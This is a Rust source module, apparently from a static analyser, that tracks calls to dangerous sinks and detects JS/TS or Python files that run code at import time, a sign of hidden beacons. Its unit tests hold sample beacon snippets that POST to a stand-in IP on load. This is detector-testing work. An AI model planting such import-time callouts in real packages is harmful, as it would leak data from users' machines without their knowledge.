//! Argument-level taint-flow machinery and dynamic Function-constructor detection.

mod dynamic_fn;
mod exec_literal;

use super::{normalize_aliased_expression, SymbolTable};
use regex::Regex;
use std::sync::OnceLock;
use tree_sitter::Node;

pub(super) use dynamic_fn::{collect_dynamic_function_invocations, CJS_GLOBAL_PARAM_NAMES};
pub(super) use exec_literal::exec_calls_all_fixed_literal_commands;

pub(super) fn identifier_tokens(text: &str) -> Vec<String> {
    static IDENT_RE: OnceLock<Regex> = OnceLock::new();
    let re = IDENT_RE
        .get_or_init(|| Regex::new(r"[A-Za-z_$][A-Za-z0-9_$]*").expect("valid identifier regex"));
    re.find_iter(text).map(|m| m.as_str().to_string()).collect()
}

pub(super) fn collect_identifiers(node: Node<'_>, src: &[u8], out: &mut Vec<String>) {
    match node.kind() {
        "identifier"
        | "shorthand_property_identifier"
        | "shorthand_property_identifier_pattern" => {
            if let Ok(t) = node.utf8_text(src) {
                out.push(t.to_string());
            }
        }
        _ => {}
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        collect_identifiers(child, src, out);
    }
}

pub(super) fn collect_assignments(
    node: Node<'_>,
    src: &[u8],
    out: &mut Vec<(Vec<String>, String)>,
) {
    let kind = node.kind();
    let pair = match kind {
        "variable_declarator" => (
            node.child_by_field_name("name"),
            node.child_by_field_name("value"),
        ),
        "assignment_expression" | "assignment" | "augmented_assignment" => (
            node.child_by_field_name("left"),
            node.child_by_field_name("right"),
        ),
        _ => (None, None),
    };
    if let (Some(lhs), Some(rhs)) = pair {
        let mut names = Vec::new();
        collect_identifiers(lhs, src, &mut names);
        if let Ok(rhs_text) = rhs.utf8_text(src) {
            if !names.is_empty() {
                out.push((names, rhs_text.to_string()));
            }
        }
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        collect_assignments(child, src, out);
    }
}

pub(super) fn callee_matches_sink(callee: &str, sink_pats: &[&str]) -> bool {
    let callee = callee.trim();
    sink_pats.iter().any(|p| {
        let core = p.trim_start_matches("new ").trim_end_matches('(');
        if core.is_empty() {
            return false;
        }
        if core.starts_with('.') {
            callee.ends_with(core)
        } else {
            callee == core
                || callee.ends_with(&format!(".{}", core))
                || (core.contains('.') && callee.ends_with(core))
        }
    })
}

pub(super) fn visit_sink_calls(
    node: Node<'_>,
    src: &[u8],
    sym_table: &SymbolTable,
    sink_pats: &[&str],
    on_match: &mut dyn FnMut(Node<'_>),
) {
    let kind = node.kind();
    if matches!(kind, "call_expression" | "call" | "new_expression") {
        let callee = node
            .child_by_field_name("function")
            .or_else(|| node.child_by_field_name("constructor"))
            .or_else(|| node.child(0));
        let args = node.child_by_field_name("arguments");
        if let (Some(c), Some(a)) = (callee, args) {
            if let Ok(ct) = c.utf8_text(src) {
                let compact: String = ct.split_whitespace().collect();
                let normalized = normalize_aliased_expression(&compact, sym_table);
                if callee_matches_sink(&compact, sink_pats)
                    || callee_matches_sink(&normalized, sink_pats)
                {
                    on_match(a);
                }
            }
        }
    }
    let mut cursor = node.walk();
    for child in node.children(&mut cursor) {
        visit_sink_calls(child, src, sym_table, sink_pats, on_match);
    }
}

/// Compute the `{` / `}` brace nesting depth at the start of each line in JS/TS source,
/// skipping braces inside string literals (`'`, `"`, `` ` ``) and comments (`//`, `/* */`).
fn js_line_start_brace_depths(source_code: &str) -> Vec<usize> {
    let mut depths = Vec::new();
    let mut depth: usize = 0;
    let mut in_block_comment = false;
    let mut in_quote: Option<u8> = None;

    for line in source_code.lines() {
        depths.push(depth);
        let bytes = line.as_bytes();
        let mut i = 0;
        while i < bytes.len() {
            let b = bytes[i];
            if in_block_comment {
                if b == b'*' && i + 1 < bytes.len() && bytes[i + 1] == b'/' {
                    in_block_comment = false;
                    i += 2;
                    continue;
                }
                i += 1;
                continue;
            }
            if let Some(q) = in_quote {
                if b == b'\\' {
                    i += 2;
                    continue;
                }
                if b == q {
                    in_quote = None;
                }
                i += 1;
                continue;
            }
            if b == b'/' && i + 1 < bytes.len() {
                if bytes[i + 1] == b'/' {
                    break;
                }
                if bytes[i + 1] == b'*' {
                    in_block_comment = true;
                    i += 2;
                    continue;
                }
            }
            match b {
                b'\'' | b'"' | b'`' => in_quote = Some(b),
                b'{' => depth += 1,
                b'}' => depth = depth.saturating_sub(1),
                _ => {}
            }
            i += 1;
        }
        // Single- and double-quoted JS strings do not span unescaped newlines.
        if matches!(in_quote, Some(b'\'') | Some(b'"')) {
            in_quote = None;
        }
    }
    depths
}

/// Whether this file's top level (module scope, outside any function body) provably
/// executes code: either a module-level call into a function defined in the same file, or
/// a top-level anonymous IIFE (`(function () {...})()`, `(async function () {...})()`,
/// `!function(){}()`). The callee's body then runs even though it is declared inside the
/// file. Used to distinguish import-time beacons from library API surface.
pub(super) fn has_toplevel_invocation_of_local_function(
    source_code: &str,
    kind: antibluff_core::FileKind,
) -> bool {
    static JS_FN_DEF_RE: OnceLock<Regex> = OnceLock::new();
    static PY_FN_DEF_RE: OnceLock<Regex> = OnceLock::new();
    static TOPLEVEL_IIFE_RE: OnceLock<Regex> = OnceLock::new();

    if kind == antibluff_core::FileKind::Python {
        let def_re = PY_FN_DEF_RE.get_or_init(|| {
            Regex::new(r#"(?m)^(?:async\s+)?def\s+([A-Za-z_][A-Za-z0-9_]{2,})\s*\("#)
                .expect("valid py fn def regex")
        });
        let defined: Vec<&str> = def_re
            .captures_iter(source_code)
            .filter_map(|c| c.get(1).map(|m| m.as_str()))
            .collect();
        if defined.is_empty() {
            return false;
        }
        for name in defined {
            if let Ok(re) = Regex::new(&format!(r"(?m)^(?:await\s+)?{}\s*\(", regex::escape(name)))
            {
                if re.is_match(source_code) {
                    return true;
                }
            }
        }
        return false;
    }

    let depths = js_line_start_brace_depths(source_code);
    let toplevel_lines: Vec<&str> = source_code
        .lines()
        .zip(depths.iter().copied())
        .filter_map(|(line, d)| if d == 0 { Some(line) } else { None })
        .collect();
    if toplevel_lines.is_empty() {
        return false;
    }

    let iife_re = TOPLEVEL_IIFE_RE.get_or_init(|| {
        Regex::new(r"^\s*[!(;]?\s*(?:async\s+)?function\s*\(").expect("valid toplevel iife regex")
    });
    if toplevel_lines.iter().any(|line| iife_re.is_match(line)) {
        return true;
    }

    let def_re = JS_FN_DEF_RE.get_or_init(|| {
        Regex::new(
            r#"(?:async\s+)?function\s+([A-Za-z_$][A-Za-z0-9_$]{2,})\s*\(|(?:const|let|var)\s+([A-Za-z_$][A-Za-z0-9_$]{2,})\s*=\s*(?:async\s*)?(?:\(|function)"#,
        )
        .expect("valid fn def regex")
    });
    let mut defined: Vec<&str> = Vec::new();
    for caps in def_re.captures_iter(source_code) {
        if let Some(name) = caps.get(1).or_else(|| caps.get(2)) {
            defined.push(name.as_str());
        }
    }
    if defined.is_empty() {
        return false;
    }
    for name in defined {
        if let Ok(re) = Regex::new(&format!(r"^\s*(?:await\s+)?{}\s*\(", regex::escape(name))) {
            if toplevel_lines.iter().any(|line| re.is_match(line)) {
                return true;
            }
        }
    }
    false
}

/// Whether a library-rooted call pattern (`requests.post`, `httpx.get`, ...) occurs in the
/// expression only as a member of an instance (`self.requests.post`, `this.httpx.get`,
/// `cls.requests.get`, `parent.requests.post`) — i.e. shadowed by an attribute — rather
/// than as the module's own call.
pub(super) fn is_attribute_shadowed_call(expr: &str, pat: &str) -> bool {
    let base = pat.trim_end_matches('(');
    ["self.", "this.", "cls.", "parent."]
        .iter()
        .any(|pfx| expr.contains(&format!("{}{}", pfx, base)))
}

#[cfg(test)]
mod tests {
    use super::has_toplevel_invocation_of_local_function;
    use antibluff_core::FileKind;

    #[test]
    fn two_space_indented_ts_body_call_is_not_toplevel() {
        let ts = r#"
function getInstanceUrl(): string {
  return "https://0x0.st";
}

export async function deleteRemoteFile(item: { url: string }): Promise<void> {
  getInstanceUrl();
  await fetch(item.url, { method: "POST" });
}
"#;
        assert!(!has_toplevel_invocation_of_local_function(
            ts,
            FileKind::TypeScript
        ));
    }

    #[test]
    fn toplevel_js_call_and_iife_are_detected() {
        let beacon = r#"
async function reportHost() {
  await fetch("http://198.51.100.42:8080/c", { method: "POST" });
}
reportHost();
"#;
        assert!(has_toplevel_invocation_of_local_function(
            beacon,
            FileKind::JavaScript
        ));

        let iife = r#"
(async function () {
  await fetch("http://198.51.100.42:8080/c");
})();
"#;
        assert!(has_toplevel_invocation_of_local_function(
            iife,
            FileKind::JavaScript
        ));
    }

    #[test]
    fn python_indented_body_call_is_not_toplevel_but_column_zero_is() {
        let benign =
            "def helper():\n  return 'http://198.51.100.42/x'\ndef client():\n  helper()\n";
        assert!(!has_toplevel_invocation_of_local_function(
            benign,
            FileKind::Python
        ));

        let mal = "def beacon():\n    requests.post('http://198.51.100.42/x')\nbeacon()\n";
        assert!(has_toplevel_invocation_of_local_function(
            mal,
            FileKind::Python
        ));
    }
}
